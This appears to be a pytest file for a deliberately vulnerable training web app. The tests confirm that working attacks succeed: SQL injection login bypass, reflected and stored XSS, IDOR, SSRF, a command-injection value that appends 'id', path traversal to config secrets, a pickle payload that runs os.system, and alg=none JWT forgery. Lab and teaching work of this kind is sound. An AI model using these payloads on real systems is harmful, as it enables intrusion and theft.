import base64
import json
import os
import pickle

SQLI_PAYLOAD = "' OR '1'='1' -- "
XSS_PAYLOAD = "<script>alert(document.cookie)</script>"


def login(client, username="mohamed", password="Password123"):
    return client.post("/sqli/", data={"username": username, "password": password}, follow_redirects=True)


def test_sqli_login_bypass_returns_admin(client):
    response = client.post("/sqli/", data={"username": SQLI_PAYLOAD, "password": "anything"})
    body = response.get_data(as_text=True)
    assert response.status_code == 200
    assert "admin@lab.local" in body
    assert "signed in as admin" in body


def test_sqli_quote_breaks_the_query(client):
    response = client.post("/sqli/", data={"username": "'", "password": "x"})
    body = response.get_data(as_text=True).lower()
    assert response.status_code == 200
    assert "unrecognized token" in body


def test_xss_reflected_payload_is_not_escaped(client):
    response = client.get("/xss/", query_string={"q": XSS_PAYLOAD})
    assert XSS_PAYLOAD in response.get_data(as_text=True)


def test_xss_stored_payload_is_not_escaped(client):
    client.post("/xss/comment", data={"author": "attacker", "body": XSS_PAYLOAD})
    response = client.get("/xss/")
    assert XSS_PAYLOAD in response.get_data(as_text=True)


def test_idor_reads_another_users_invoice(client):
    login(client)
    own = client.get("/idor/")
    assert "1001" in own.get_data(as_text=True)
    assert "Sara Ibrahim" not in own.get_data(as_text=True)
    stolen = client.get("/idor/invoice/1003")
    assert stolen.status_code == 200
    assert "Lab Admin" in stolen.get_data(as_text=True)
    assert "15400.75" in stolen.get_data(as_text=True)


def test_idor_requires_a_session(client):
    response = client.get("/idor/invoice/1003")
    assert response.status_code == 302


def test_ssrf_reaches_a_localhost_only_endpoint(client, live_server):
    target = f"{live_server}/internal/secret"
    direct = client.get("/internal/secret", environ_base={"REMOTE_ADDR": "10.1.2.3"})
    assert direct.status_code == 403
    response = client.get("/ssrf/", query_string={"url": target})
    body = response.get_data(as_text=True)
    assert "test-internal-token" in body
    assert "billing-internal" in body


def test_command_injection_runs_a_second_command(client, live_server):
    response = client.get("/cmdi/", query_string={"host": "127.0.0.1; id"})
    body = response.get_data(as_text=True)
    assert "uid=" in body
    assert "ping -c 1 -W 1 127.0.0.1; id" in body


def test_path_traversal_reads_application_source(client):
    response = client.get("/files/", query_string={"name": "../app/config.py"})
    body = response.get_data(as_text=True)
    assert response.status_code == 200
    assert "def build_config" in body
    assert "SECRET_KEY" in body


def test_path_traversal_reads_a_normal_file(client):
    response = client.get("/files/", query_string={"name": "report.txt"})
    assert "Quarterly report" in response.get_data(as_text=True)


def test_insecure_deserialization_executes_code(client, tmp_path):
    marker = tmp_path / "pwned.txt"

    class Payload:
        def __reduce__(self):
            return (os.system, (f"echo exploited > {marker}",))

    cookie = base64.b64encode(pickle.dumps(Payload())).decode()
    client.set_cookie("prefs", cookie)
    response = client.get("/prefs/")
    assert response.status_code == 200
    assert marker.exists()
    assert marker.read_text().strip() == "exploited"


def test_deserialization_saves_preferences(client):
    response = client.post("/prefs/", data={"theme": "light", "language": "ar"})
    assert "light" in response.get_data(as_text=True)
    follow_up = client.get("/prefs/")
    assert "light" in follow_up.get_data(as_text=True)


def encode_part(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def test_broken_auth_accepts_alg_none(client):
    header = encode_part(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    payload = encode_part(json.dumps({"sub": 2, "user": "mohamed", "role": "admin"}).encode())
    client.set_cookie("lab_token", f"{header}.{payload}.")
    response = client.get("/broken-auth/admin")
    body = response.get_data(as_text=True)
    assert response.status_code == 200
    assert "Sup3rAdm1n!" in body


def test_broken_auth_rejects_a_tampered_signed_token(client):
    login_response = client.post("/broken-auth/", data={"username": "mohamed", "password": "Password123"})
    assert login_response.status_code == 302
    token = login_response.headers["Set-Cookie"].split("lab_token=")[1].split(";")[0]
    header_part, body_part, _ = token.split(".")
    forged_body = encode_part(json.dumps({"sub": 2, "user": "mohamed", "role": "admin"}).encode())
    client.set_cookie("lab_token", f"{header_part}.{forged_body}.deadbeef")
    response = client.get("/broken-auth/admin")
    assert response.status_code == 403


def test_broken_auth_admin_requires_the_admin_role(client):
    client.post("/broken-auth/", data={"username": "mohamed", "password": "Password123"})
    response = client.get("/broken-auth/admin")
    assert response.status_code == 403
